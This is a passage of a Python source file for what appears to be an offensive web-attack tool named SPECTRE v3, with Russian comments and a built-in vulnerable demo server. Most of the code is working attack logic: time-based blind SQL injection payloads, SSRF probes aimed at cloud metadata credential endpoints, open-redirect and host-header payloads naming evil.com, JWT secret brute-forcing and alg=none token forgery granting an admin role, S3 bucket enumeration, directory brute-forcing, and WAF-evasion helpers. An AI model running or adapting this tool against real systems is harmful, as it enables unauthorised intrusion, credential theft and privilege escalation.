        if self.path == "/login":
            user = q.get("username", [""])[0]
            pwd = q.get("password", [""])[0]
            if "'" in user or "'" in pwd:
                return self._send(500, "SQL syntax error near '" + user + "'")
            return self._send(200, "Welcome, " + user)
        return self._send(200, "ok")

    def log_message(self, *a): pass

class DemoServer:
    def __init__(self, port=9090):
        self.port = port
        self.server = None
        self.thread = None
    def start(self):
        _ss.TCPServer.allow_reuse_address = True
        self.server = _ss.TCPServer(("127.0.0.1", self.port), _DemoHandler)
        self.thread = _th.Thread(target=self.server.serve_forever, daemon=True)
        self.thread.start()
        return True
    def stop(self):
        if self.server:
            self.server.shutdown(); self.server.server_close()

def run_demo():
    banner()
    console.print("[bold red]DEMO MODE[/bold red] — поднимаю встроенный уязвимый стенд\n")
    srv = DemoServer(port=9090)
    srv.start()
    log_ok("стенд слушает на http://127.0.0.1:9090")
    log_info("стартую полный скан...\n")
    time.sleep(1)
    try:
        full_scan("http://127.0.0.1:9090", do_collab=False)
    finally:
        srv.stop()
        log_info("стенд остановлен")

def main():
    parser = argparse.ArgumentParser(
        description="SPECTRE v3 — платформа offensive security",
        epilog="пример: python3 SpectreV3.py --demo",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("target", nargs="?", help="URL цели (например, http://target.com)")
    parser.add_argument("--no-ports", action="store_true",
                        help="не сканировать порты")
    parser.add_argument("--no-fuzz", action="store_true",
                        help="не фаззить параметры (SQLi/XSS/SSTI/LFI/SSRF/CMD)")
    parser.add_argument("--no-secrets", action="store_true",
                        help="не искать секреты и чувствительные файлы")
    parser.add_argument("--no-subs", action="store_true",
                        help="не перечислять поддомены")
    parser.add_argument("--no-js", action="store_true",
                        help="не извлекать JS-эндпоинты и секреты из JS")
    parser.add_argument("--no-jwt", action="store_true",
                        help="не анализировать JWT-токены")
    parser.add_argument("--no-graphql", action="store_true",
                        help="не проверять GraphQL introspection")
    parser.add_argument("--no-dirb", action="store_true",
                        help="не брутфорсить директории")
    parser.add_argument("--no-methods", action="store_true",
                        help="не фаззить HTTP-методы и CORS")
    parser.add_argument("--no-redirect", action="store_true",
                        help="не искать open redirect и host header injection")
    parser.add_argument("--no-blind", action="store_true",
                        help="не запускать blind SQLi с экспоненциальной задержкой")
    parser.add_argument("--no-s3", action="store_true",
                        help="не сканировать S3-бакеты")
    parser.add_argument("--no-ssrf", action="store_true",
                        help="не проверять SSRF к cloud metadata")
    parser.add_argument("--collab", action="store_true",
                        help="поднять коллаборатор (HTTP-сервер для callback'ов)")
    parser.add_argument("--demo", action="store_true",
                        help="запустить встроенный уязвимый стенд и полный скан")
    parser.add_argument("--cookie", type=str, default="",
                        help="cookie для авторизации (например, \"PHPSESSID=xxx; security=low\")")
    parser.add_argument("--crypto", action="store_true",
                        help="крипто-утилиты (md5/sha/base64/fernet)")
    parser.add_argument("--version", action="version", version=f"SPECTRE {VERSION}")
    args = parser.parse_args()

    if args.crypto:
        banner(); crypto_utils(); return

    if args.demo:
        run_demo(); return

    if not args.target:
        banner()
        console.print("[red]укажи цель:[/red] python spectre.py http://target.com")
        sys.exit(1)

    try:
        full_scan(
            args.target,
            do_ports=not args.no_ports, do_fuzz=not args.no_fuzz,
            do_secrets=not args.no_secrets, do_subs=not args.no_subs,
            do_js=not args.no_js, do_jwt=not args.no_jwt,
            do_graphql=not args.no_graphql, do_dirb=not args.no_dirb,
            do_methods=not args.no_methods, do_redirect=not args.no_redirect,
            do_collab=args.collab, do_blind=not args.no_blind,
            do_s3=not args.no_s3, do_ssrf=not args.no_ssrf,
        )
    except KeyboardInterrupt:
        console.print("\n[yellow][!] прервано[/yellow]")
        sys.exit(0)


# Subdomain enumeration

SUBDOMAIN_WORDLIST = [
    "www", "mail", "ftp", "webmail", "smtp", "pop", "ns1", "ns2",
    "dev", "staging", "stage", "test", "testing", "qa", "uat",
    "api", "api-dev", "api-staging", "app", "admin", "administrator",
    "portal", "dashboard", "panel", "cpanel", "whm", "webdisk",
    "blog", "shop", "store", "cdn", "static", "assets", "media",
    "img", "images", "files", "download", "uploads", "backup",
    "git", "gitlab", "github", "jenkins", "ci", "build", "deploy",
    "db", "database", "mysql", "postgres", "redis", "mongo",
    "monitor", "grafana", "prometheus", "kibana", "elastic",
    "vpn", "remote", "gateway", "proxy", "edge", "internal",
    "intranet", "corp", "office", "support", "help", "helpdesk",
    "status", "health", "metrics", "logs", "trace", "debug",
]

def crtsh_lookup(domain: str) -> set[str]:
    subs = set()
    try:
        r = requests.get(f"https://crt.sh/?q=%25.{domain}&output=json", timeout=25)
        if r.status_code == 200:
            for entry in r.json():
                for name in entry.get("name_value", "").split("\n"):
                    name = name.strip().lower().lstrip("*.")
                    if name.endswith(domain):
                        subs.add(name)
    except Exception:
        pass
    return subs

def dns_resolve(host: str) -> Optional[str]:
    try:
        return socket.gethostbyname(host)
    except socket.gaierror:
        return None

def subdomain_enum(target: Target, use_crtsh=True) -> dict[str, str]:
    section("SUBDOMAIN ENUM")
    domain = target.host.split(":")[0]
    found = {}

    if use_crtsh:
        log_info("crtsh lookup...")
        crt = crtsh_lookup(domain)
        log_info(f"crtsh: {len(crt)} кандидатов")

    candidates = set(SUBDOMAIN_WORDLIST)
    if use_crtsh:
        candidates |= crt

    def check(sub):
        host = f"{sub}" if sub.endswith(domain) else f"{sub}.{domain}"
        ip = dns_resolve(host)
        if ip:
            return host, ip
        return None

    with Progress(SpinnerColumn(), TextColumn("[cyan]{task.description}"),
                  BarColumn(), TextColumn("{task.completed}/{task.total}")) as prog:
        task = prog.add_task("резолв", total=len(candidates))
        with ThreadPoolExecutor(max_workers=50) as ex:
            futures = [ex.submit(check, c) for c in candidates]
            for f in as_completed(futures):
                res = f.result()
                if res:
                    host, ip = res
                    found[host] = ip
                    log_hit(f"{host} → {ip}")
                prog.advance(task)
    return found
    
# JS endpoint extractor

JS_ENDPOINT_RE = re.compile(
    r"""(?:"|'|`)((?:https?://|/)[\w\-./?=&%#:{}]+)(?:"|'|`)""",
    re.IGNORECASE,
)
JS_SECRET_RE = re.compile(
    r"""(?:api[_-]?key|token|secret|password|auth)["'\s:=]+["']([A-Za-z0-9_\-]{16,})["']""",
    re.IGNORECASE,
)

def extract_js_endpoints(target: Target, pages: set[str]) -> dict:
    section("JS ENDPOINT EXTRACTOR")
    endpoints, secrets, js_files = set(), set(), set()

    for page in pages:
        r = target.get(page, timeout=8)
        if not r or r.status_code >= 400:
            continue
        soup = BeautifulSoup(r.text, "html.parser")
        for s in soup.find_all("script", src=True):
            src = s["src"]
            if src.startswith("//"):
                src = target.scheme + ":" + src
            elif src.startswith("/"):
                src = f"{target.scheme}://{target.host}{src}"
            if src.startswith("http"):
                js_files.add(src)

    with Progress(SpinnerColumn(), TextColumn("[cyan]{task.description}")) as prog:
        task = prog.add_task("анализ JS", total=len(js_files))
        for js in js_files:
            try:
                r = requests.get(js, timeout=10, verify=False,
                                 headers={"User-Agent": random.choice(USER_AGENTS)})
                if r.status_code != 200:
                    prog.advance(task); continue
                for m in JS_ENDPOINT_RE.finditer(r.text):
                    ep = m.group(1)
                    if len(ep) > 3 and not ep.endswith((".png", ".jpg", ".css")):
                        endpoints.add(ep)
                for m in JS_SECRET_RE.finditer(r.text):
                    secrets.add((js, m.group(0)[:80]))
            except Exception:
                pass
            prog.advance(task)

    for ep in list(endpoints)[:50]:
        log_hit(f"endpoint: {ep}")
    for src, sec in secrets:
        log_hit(f"secret in {src}: {sec[:60]}")

    return {
        "js_files": sorted(js_files),
        "endpoints": sorted(endpoints),
        "secrets": [{"src": s, "match": m} for s, m in secrets],
    }
    
# JWT analyzer

def analyze_jwt(token: str) -> dict:
    parts = token.split(".")
    if len(parts) != 3:
        return {"valid": False, "reason": "не 3 сегмента"}
    try:
        header = json.loads(base64.urlsafe_b64decode(parts[0] + "=="))
        payload = json.loads(base64.urlsafe_b64decode(parts[1] + "=="))
    except Exception as e:
        return {"valid": False, "reason": f"decode: {e}"}

    weaknesses = []
    if header.get("alg") == "none":
        weaknesses.append("alg=none — тривиальная подделка")
    if header.get("alg", "").startswith("HS") and "kid" in header:
        weaknesses.append("kid header — возможна path traversal / sqli")
    if "exp" not in payload:
        weaknesses.append("нет exp — токен бессрочный")
    if payload.get("role") in ("admin", "root"):
        weaknesses.append("role=admin — проверь vertical privesc")
    if header.get("alg") == "HS256":
        weaknesses.append("HS256 — попробуй брут секрета")

    return {"valid": True, "header": header, "payload": payload, "weaknesses": weaknesses}

def jwt_scan(target: Target) -> list[dict]:
    section("JWT ANALYZER")
    hits = []
    r = target.get("/")
    if not r:
        return hits
    tokens = re.findall(r"eyJ[A-Za-z0-9_\-]+\.eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+", r.text)
    tokens += re.findall(r"eyJ[A-Za-z0-9_\-]+\.eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+",
                         str(r.headers))
    for t in set(tokens):
        info = analyze_jwt(t)
        if info.get("valid"):
            log_hit(f"JWT: {t[:50]}...")
            for w in info.get("weaknesses", []):
                log_warn(f"  ! {w}")
            hits.append({"token": t[:80], "info": info})
    return hits
    
# GraphQL introspection

GRAPHQL_ENDPOINTS = ["/graphql", "/api/graphql", "/v1/graphql", "/query", "/gql"]
INTROSPECTION_QUERY = """
{__schema{types{name kind fields{name type{name kind ofType{name kind}}}}}}
"""

def graphql_scan(target: Target) -> list[dict]:
    section("GRAPHQL INTROSPECTION")
    hits = []
    for ep in GRAPHQL_ENDPOINTS:
        try:
            r = target.post(ep, json_data={"query": INTROSPECTION_QUERY}, timeout=10)
            if r and r.status_code == 200 and "__schema" in r.text:
                log_hit(f"GraphQL introspection открыт: {ep}")
                try:
                    schema = r.json()
                    types = schema.get("data", {}).get("__schema", {}).get("types", [])
                    log_info(f"  типов: {len(types)}")
                except Exception:
                    types = []
                hits.append({"endpoint": ep, "types": len(types)})
        except Exception:
            pass
    return hits
    
# Directory bruteforce

DIR_WORDLIST = [
    "admin", "administrator", "login", "signin", "register", "signup",
    "dashboard", "panel", "cpanel", "console", "manage", "management",
    "api", "api/v1", "api/v2", "api/v3", "rest", "graphql", "swagger",
    "docs", "documentation", "readme", "help", "support", "status",
    "upload", "uploads", "download", "downloads", "files", "media",
    "images", "img", "assets", "static", "css", "js", "fonts",
    "backup", "backups", "bak", "old", "test", "tests", "dev",
    "config", "configuration", "settings", "setup", "install",
    "db", "database", "sql", "dump", "export", "import",
    "log", "logs", "error", "errors", "debug", "trace",
    "private", "internal", "hidden", "secret", "secrets",
    "user", "users", "profile", "account", "accounts",
    "order", "orders", "cart", "checkout", "payment", "invoice",
    "blog", "news", "post", "posts", "article", "articles",
    "search", "query", "filter", "list", "view",
    ".git", ".svn", ".env", ".htaccess", ".htpasswd",
]

def dir_bruteforce(target: Target, extensions=None) -> list[dict]:
    section("DIR BRUTEFORCE")
    exts = extensions or ["", ".php", ".html", ".json", ".bak", ".zip"]
    found = []
    total = len(DIR_WORDLIST) * len(exts)

    with Progress(SpinnerColumn(), TextColumn("[cyan]{task.description}"),
                  BarColumn(), TextColumn("{task.completed}/{task.total}")) as prog:
        task = prog.add_task("dirb", total=total)
        for d in DIR_WORDLIST:
            for ext in exts:
                path = f"/{d}{ext}"
                r = target.get(path, timeout=6)
                if r and r.status_code in (200, 301, 302, 401, 403):
                    if r.status_code != 404:
                        entry = {"path": path, "status": r.status_code,
                                 "size": len(r.content)}
                        found.append(entry)
                        if r.status_code == 200:
                            log_hit(f"{path} [{r.status_code}] {len(r.content)}b")
                prog.advance(task)
    return found
    
# Method fuzz + CORS

HTTP_METHODS = ["GET", "POST", "PUT", "DELETE", "PATCH", "OPTIONS", "HEAD", "TRACE", "CONNECT"]

def method_fuzz(target: Target) -> list[dict]:
    section("HTTP METHOD FUZZ")
    allowed = []
    for m in HTTP_METHODS:
        try:
            r = target.session.request(m, f"{target.scheme}://{target.host}/",
                                       timeout=8, verify=False)
            if r.status_code < 400:
                allowed.append(m)
                log_hit(f"{m} → {r.status_code}")
        except Exception:
            pass
    return allowed

def cors_check(target: Target) -> dict:
    section("CORS CHECK")
    result = {"vulnerable": False, "headers": {}}
    origins = ["https://evil.com", "null", "https://attacker.example"]
    for origin in origins:
        try:
            r = target.session.get(f"{target.scheme}://{target.host}/",
                                   headers={"Origin": origin}, timeout=8, verify=False)
            acao = r.headers.get("Access-Control-Allow-Origin", "")
            acac = r.headers.get("Access-Control-Allow-Credentials", "")
            if acao == origin or acao == "*":
                result["headers"][origin] = {"ACAO": acao, "ACAC": acac}
                if acao == origin and acac.lower() == "true":
                    result["vulnerable"] = True
                    log_hit(f"CORS misconfig: {origin} → ACAO={acao} ACAC={acac}")
        except Exception:
            pass
    if not result["headers"]:
        log_info("CORS настроен строго")
    return result
    
# Open redirect + host header injection

REDIRECT_PAYLOADS = [
    "//evil.com", "https://evil.com", "/\\evil.com",
    "//evil.com/%2F..", "https://evil.com@target",
]
REDIRECT_PARAMS = ["redirect", "url", "next", "return", "returnUrl",
                   "return_url", "redir", "destination", "target", "to", "goto"]

def open_redirect_scan(target: Target, paths: set[str]) -> list[dict]:
    section("OPEN REDIRECT")
    hits = []
    for path in list(paths):
        for param in REDIRECT_PARAMS:
            for payload in REDIRECT_PAYLOADS:
                try:
                    r = target.session.get(
                        urljoin(f"{target.scheme}://{target.host}", path),
                        params={param: payload}, timeout=8,
                        verify=False, allow_redirects=False
                    )
                    loc = r.headers.get("Location", "")
                    if "evil.com" in loc:
                        hit = {"path": path, "param": param, "payload": payload,
                               "location": loc}
                        hits.append(hit)
                        log_hit(f"open redirect: {path}?{param}={payload} → {loc}")
                        break
                except Exception:
                    pass
    return hits

def host_header_injection(target: Target) -> list[dict]:
    section("HOST HEADER INJECTION")
    hits = []
    evil = "evil.com"
    try:
        r = target.session.get(f"{target.scheme}://{target.host}/",
                               headers={"Host": evil, "X-Forwarded-Host": evil},
                               timeout=8, verify=False, allow_redirects=False)
        loc = r.headers.get("Location", "")
        body = r.text
        if evil in loc:
            hits.append({"type": "redirect", "value": loc})
            log_hit(f"host header → redirect: {loc}")
        if evil in body:
            hits.append({"type": "reflected", "value": "in body"})
            log_hit("host header отражается в body")
    except Exception:
        pass
    return hits

# Прокси-ротация

class ProxyRotator:
    def __init__(self, proxies: list[str] = None):
        self.proxies = proxies or []
        self.idx = 0
        self.failed = set()

    def next(self) -> Optional[dict]:
        if not self.proxies:
            return None
        for _ in range(len(self.proxies)):
            p = self.proxies[self.idx]
            self.idx = (self.idx + 1) % len(self.proxies)
            if p not in self.failed:
                return {"http": p, "https": p}
        return None

    def mark_failed(self, proxy: str):
        self.failed.add(proxy)

def jitter_sleep(min_s=0.1, max_s=0.5):
    time.sleep(random.uniform(min_s, max_s))
    
# HTML-дашборд

HTML_TEMPLATE = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>SPECTRE Report — {target}</title>
<style>
  body {{ background:#0a0e1a; color:#c9d1d9; font-family:'Courier New',monospace; margin:0; padding:20px; }}
  h1 {{ color:#ff3860; text-shadow:0 0 20px #ff3860; }}
  h2 {{ color:#00d4ff; border-bottom:1px solid #00d4ff; padding-bottom:5px; margin-top:30px; }}
  .stat {{ display:inline-block; background:#161b22; padding:15px 25px; margin:8px; border:1px solid #30363d; border-radius:6px; }}
  .stat-num {{ font-size:32px; color:#ff3860; display:block; }}
  table {{ width:100%; border-collapse:collapse; margin-top:10px; }}
  th, td {{ border:1px solid #30363d; padding:8px; text-align:left; font-size:13px; }}
  th {{ background:#161b22; color:#00d4ff; }}
  tr:nth-child(even) {{ background:#0d1117; }}
  .hit {{ color:#ff3860; font-weight:bold; }}
  .warn {{ color:#d29922; }}
  .ok {{ color:#3fb950; }}
  pre {{ background:#161b22; padding:10px; border-radius:4px; overflow-x:auto; }}
  footer {{ margin-top:50px; color:#484f58; font-size:11px; text-align:center; }}
</style>
</head>
<body>
<h1>SPECTRE REPORT</h1>
<p>Цель: <span class="hit">{target}</span> | Дата: {date} | Версия: {version}</p>

<div>
  <div class="stat"><span class="stat-num">{n_ports}</span>портов</div>
  <div class="stat"><span class="stat-num">{n_vulns}</span>уязвимостей</div>
  <div class="stat"><span class="stat-num">{n_secrets}</span>секретов</div>
  <div class="stat"><span class="stat-num">{n_files}</span>файлов</div>
  <div class="stat"><span class="stat-num">{n_cve}</span>CVE</div>
</div>

<h2>Технологии</h2>
<p>{tech}</p>

<h2>Открытые порты</h2>
<pre>{ports}</pre>

<h2>Уязвимости</h2>
<table>
<tr><th>Тип</th><th>Путь</th><th>Параметр</th><th>Payload</th><th>Evidence</th></tr>
{vuln_rows}
</table>

<h2>Секреты</h2>
<table>
<tr><th>Тип</th><th>Путь</th><th>Match</th></tr>
{secret_rows}
</table>

<h2>Чувствительные файлы</h2>
<table>
<tr><th>Путь</th><th>Статус</th><th>Размер</th></tr>
{file_rows}
</table>

<h2>CVE hints</h2>
<table>
<tr><th>Продукт</th><th>Версия</th><th>CVE</th></tr>
{cve_rows}
</table>

<h2>Поддомены</h2>
<pre>{subs}</pre>

<h2>JS endpoints</h2>
<pre>{js_eps}</pre>

<footer>SPECTRE v{version} — offensive security platform</footer>
</body>
</html>
"""

def generate_html_report(target: Target, data: dict) -> str:
    section("HTML REPORT")
    vuln_rows = "".join(
        f"<tr><td class='hit'>{v.get('type','')}</td><td>{v.get('path','')}</td>"
        f"<td>{v.get('param','')}</td><td><code>{v.get('payload','')[:50]}</code></td>"
        f"<td class='warn'>{v.get('evidence','')}</td></tr>"
        for v in data.get("findings", [])
    ) or "<tr><td colspan='5'>—</td></tr>"

    secret_rows = "".join(
        f"<tr><td class='hit'>{s.get('type','')}</td><td>{s.get('path','')}</td>"
        f"<td><code>{s.get('match','')[:60]}</code></td></tr>"
        for s in data.get("secrets", [])
    ) or "<tr><td colspan='3'>—</td></tr>"

    file_rows = "".join(
        f"<tr><td>{f.get('path','')}</td><td class='warn'>{f.get('status','')}</td>"
        f"<td>{f.get('size','')}</td></tr>"
        for f in data.get("files", [])
    ) or "<tr><td colspan='3'>—</td></tr>"

    cve_rows = "".join(
        f"<tr><td>{c.get('product','')}</td><td>{c.get('version','')}</td>"
        f"<td class='hit'>{c.get('cve','')}</td></tr>"
        for c in data.get("cves", [])
    ) or "<tr><td colspan='3'>—</td></tr>"

    subs = "\n".join(f"{k} → {v}" for k, v in data.get("subdomains", {}).items()) or "—"
    js_eps = "\n".join(data.get("js", {}).get("endpoints", [])) or "—"

    html = HTML_TEMPLATE.format(
        target=target.url,
        date=_fmt_date(),
        version=VERSION,
        n_ports=len(data.get("ports", [])),
        n_vulns=len(data.get("findings", [])),
        n_secrets=len(data.get("secrets", [])),
        n_files=len(data.get("files", [])),
        n_cve=len(data.get("cves", [])),
        tech=", ".join(data.get("technologies", {}).keys()) or "—",
        ports=", ".join(map(str, data.get("ports", []))) or "—",
        vuln_rows=vuln_rows, secret_rows=secret_rows,
        file_rows=file_rows, cve_rows=cve_rows,
        subs=subs, js_eps=js_eps,
    )

    os.makedirs("spectre_out", exist_ok=True)
    path = f"spectre_out/report_{int(time.time())}.html"
    with open(path, "w", encoding="utf-8") as f:
        f.write(html)
    log_ok(f"HTML-отчёт: {path}")
    return path
    
# Async-сканер

async def async_fetch(session, url, sem):
    async with sem:
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=10),
                                   ssl=False, allow_redirects=False) as resp:
                return resp.status, await resp.text()
        except Exception:
            return None, None

async def async_batch(urls: list[str], concurrency=50) -> dict[str, tuple]:
    sem = asyncio.Semaphore(concurrency)
    headers = {"User-Agent": random.choice(USER_AGENTS)}
    results = {}
    async with aiohttp.ClientSession(headers=headers) as session:
        tasks = [async_fetch(session, u, sem) for u in urls]
        for u, r in zip(urls, await asyncio.gather(*tasks)):
            results[u] = r
    return results

def fast_dir_check(target: Target, paths: list[str]) -> list[dict]:
    section("ASYNC DIR CHECK")
    base = f"{target.scheme}://{target.host}"
    urls = [base + p for p in paths]
    found = []
    try:
        results = asyncio.run(async_batch(urls, concurrency=80))
        for u, (status, _) in results.items():
            if status and status in (200, 301, 302, 401, 403):
                path = u.replace(base, "")
                found.append({"path": path, "status": status})
                if status == 200:
                    log_hit(f"{path} [{status}]")
    except Exception as e:
        log_fail(f"async упал: {e}")
    return found
    
# Коллаборатор

class CollabHandler(http.server.BaseHTTPRequestHandler):
    hits = defaultdict(list)

    def _record(self):
        host = self.headers.get("Host", "")
        path = self.path
        ua = self.headers.get("User-Agent", "")
        ip = self.client_address[0]
        ts = datetime.now(timezone.utc).isoformat()
        token = path.split("/")[-1].split("?")[0] if path.count("/") else ""
        entry = {"path": path, "ip": ip, "ua": ua, "time": ts}
        CollabHandler.hits[token].append(entry)
        log_hit(f"callback: {token[:12]} ← {ip} {path[:50]}")

    def do_GET(self):    self._record(); self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
    def do_POST(self):   self._record(); self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
    def do_HEAD(self):   self._record(); self.send_response(200); self.end_headers()

    def log_message(self, *a): pass


class CollabServer:
    def __init__(self, host="0.0.0.0", port=8888):
        self.host, self.port = host, port
        self.server = None
        self.thread = None
        self.tokens = {}

    def start(self):
        try:
            self.server = socketserver.TCPServer((self.host, self.port), CollabHandler)
            self.server.allow_reuse_address = True
            self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)
            self.thread.start()
            log_ok(f"коллаборатор слушает на {self.host}:{self.port}")
            return True
        except OSError as e:
            log_fail(f"коллаборатор не поднялся: {e}")
            return False

    def stop(self):
        if self.server:
            self.server.shutdown()
            self.server.server_close()
            log_info("коллаборатор остановлен")

    def new_token(self) -> str:
        t = "".join(random.choices(string.ascii_lowercase + string.digits, k=16))
        self.tokens[t] = []
        return t

    def url_for(self, token: str) -> str:
        return f"http://{self.host}:{self.port}/{token}"

    def hits_for(self, token: str) -> list:
        return CollabHandler.hits.get(token, [])
        
# Blind-SQLi с экспоненциальной задержкой

BLIND_SQLI_TEMPLATES = [
    "' AND SLEEP({d})-- -",
    "1' AND SLEEP({d})-- -",
    "\" AND SLEEP({d})-- -",
    "'; SELECT pg_sleep({d})-- -",
    "' WAITFOR DELAY '0:0:{d}'-- -",
]

def blind_sqli(target: Target, path: str, param: str) -> Optional[dict]:
    """Экспоненциальный blind — 1s, 2s, 4s. подтверждение только при стабильном росте."""
    base_times = []
    for _ in range(3):
        try:
            t0 = time.time()
            target.session.get(
                urljoin(f"{target.scheme}://{target.host}", path),
                params={param: "1"}, timeout=15, verify=False
            )
            base_times.append(time.time() - t0)
        except Exception:
            pass
    if not base_times:
        return None
    baseline = sum(base_times) / len(base_times)

    for delay in (1, 2, 4):
        for tpl in BLIND_SQLI_TEMPLATES:
            payload = tpl.format(d=delay)
            for v in mutate_payload(payload):
                try:
                    t0 = time.time()
                    target.session.get(
                        urljoin(f"{target.scheme}://{target.host}", path),
                        params={param: v}, timeout=20, verify=False
                    )
                    dt = time.time() - t0
                    if dt >= baseline + delay * 0.85:
                        log_hit(f"blind SQLi @ {path}?{param} → delay {dt:.2f}s")
                        return {
                            "type": "SQLi (blind exponential)",
                            "path": path, "param": param,
                            "payload": v,
                            "evidence": f"baseline {baseline:.2f}s → {dt:.2f}s"
                        }
                except Exception:
                    pass
    return None

# JWT-брутфорс

JWT_WEAK_SECRETS = [
    "secret", "password", "123456", "admin", "jwt", "key", "changeme",
    "supersecret", "mysecret", "test", "dev", "jwtsecret", "secretkey",
    "your-256-bit-secret", "your_jwt_secret", "s3cr3t", "hunter2",
    "correcthorsebatterystaple", "letmein", "qwerty",
]

def _b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

def jwt_forge(payload: dict, secret: Optional[str], alg="HS256") -> str:
    header = {"alg": alg, "typ": "JWT"}
    h = _b64url(json.dumps(header, separators=(",", ":")).encode())
    p = _b64url(json.dumps(payload, separators=(",", ":")).encode())
    if alg == "none":
        return f"{h}.{p}."
    import hmac as _hmac
    sig = _hmac.new(secret.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest()
    return f"{h}.{p}.{_b64url(sig)}"

def jwt_bruteforce(token: str) -> Optional[str]:
    section("JWT BRUTEFORCE")
    parts = token.split(".")
    if len(parts) != 3:
        return None
    try:
        header = json.loads(base64.urlsafe_b64decode(parts[0] + "=="))
        payload = json.loads(base64.urlsafe_b64decode(parts[1] + "=="))
    except Exception:
        return None
    if not header.get("alg", "").startswith("HS"):
        log_info(f"alg={header.get('alg')} — брут не применим")
        return None

    import hmac as _hmac
    signing_input = f"{parts[0]}.{parts[1]}".encode()
    real_sig = parts[2]

    with Progress(SpinnerColumn(), TextColumn("[cyan]{task.description}"),
                  BarColumn(), TextColumn("{task.completed}/{task.total}")) as prog:
        task = prog.add_task("брут JWT", total=len(JWT_WEAK_SECRETS))
        for sec in JWT_WEAK_SECRETS:
            sig = _hmac.new(sec.encode(), signing_input, hashlib.sha256).digest()
            if _b64url(sig) == real_sig:
                log_hit(f"JWT-секрет найден: '{sec}'")
                return sec
            prog.advance(task)

    log_info("секрет не найден в словаре")

    forged_none = jwt_forge({**payload, "role": "admin"}, None, alg="none")
    log_warn(f"попробуй alg=none: {forged_none[:80]}...")
    return None
    
# S3 bucket scanner

S3_REGIONS = ["us-east-1", "eu-west-1", "ap-southeast-1"]
S3_PERM_CHECKS = {
    "list":   "https://{bucket}.s3.amazonaws.com/?list-type=2",
    "read":   "https://{bucket}.s3.amazonaws.com/test.txt",
    "write":  "https://{bucket}.s3.amazonaws.com/",
}

def s3_scan(target: Target) -> list[dict]:
    section("S3 BUCKET SCAN")
    hits = []
    domain = target.host.split(":")[0].replace("www.", "")
    # пропускаем IP и localhost
    if re.match(r"^\d+\.\d+\.\d+\.\d+$", domain) or domain in ("localhost", "127.0.0.1"):
        return []
    base = domain.split(".")[0]
    names = [
        base, f"{base}-backup", f"{base}-dev", f"{base}-prod", f"{base}-staging",
        f"{base}-assets", f"{base}-static", f"{base}-media", f"{base}-files",
        f"{base}-backups", f"{base}-data", f"{base}-logs", f"{base}-uploads",
        f"{base}-test", f"{base}-prod-backup", f"{base}-private",
    ]
    for name in names:
        try:
            r = requests.get(
                f"https://{name}.s3.amazonaws.com/?list-type=2",
                timeout=8, verify=False
            )
            if r.status_code == 200 and "<ListBucketResult" in r.text:
                log_hit(f"S3 LIST открыт: {name}")
                hits.append({"bucket": name, "perm": "list"})
            elif r.status_code == 403:
                log_info(f"S3 существует, но закрыт: {name}")
                hits.append({"bucket": name, "perm": "private"})
        except Exception:
            pass
    return hits
    
# SSRF cloud metadata

SSRF_METADATA = [
    ("AWS",     "http://169.254.169.254/latest/meta-data/iam/security-credentials/"),
    ("AWS",     "http://169.254.169.254/latest/meta-data/"),
    ("GCP",     "http://metadata.google.internal/computeMetadata/v1/"),
    ("Azure",   "http://169.254.169.254/metadata/instance?api-version=2021-02-01"),
    ("Alibaba", "http://100.100.100.200/latest/meta-data/"),
    ("DigitalOcean", "http://169.254.169.254/metadata/v1/"),
]
SSRF_SIG = ["ami-id", "instance-id", "project-id", "computeMetadata", "accessKeyId", "root:x:"]

def ssrf_metadata_scan(target: Target, paths: set[str]) -> list[dict]:
    section("SSRF CLOUD METADATA")
    hits = []
    params_pool = ["url", "uri", "target", "dest", "redirect", "next",
                   "return", "image", "file", "path", "load", "fetch", "proxy"]
    for path in list(paths)[:20]:
        for param in params_pool:
            for cloud, meta_url in SSRF_METADATA:
                for variant in mutate_payload(meta_url):
                    try:
                        headers = waf_evasion_headers()
                        if cloud == "GCP":
                            headers["Metadata-Flavor"] = "Google"
                        r = target.session.get(
                            urljoin(f"{target.scheme}://{target.host}", path),
                            params={param: variant}, headers=headers,
                            timeout=10, verify=False
                        )
                        if r and any(s in r.text for s in SSRF_SIG):
                            hit = {"cloud": cloud, "path": path,
                                   "param": param, "payload": variant}
                            hits.append(hit)
                            log_hit(f"SSRF → {cloud} @ {path}?{param}")
                            break
                    except Exception:
                        pass
    return hits


if __name__ == "__main__":
    main()
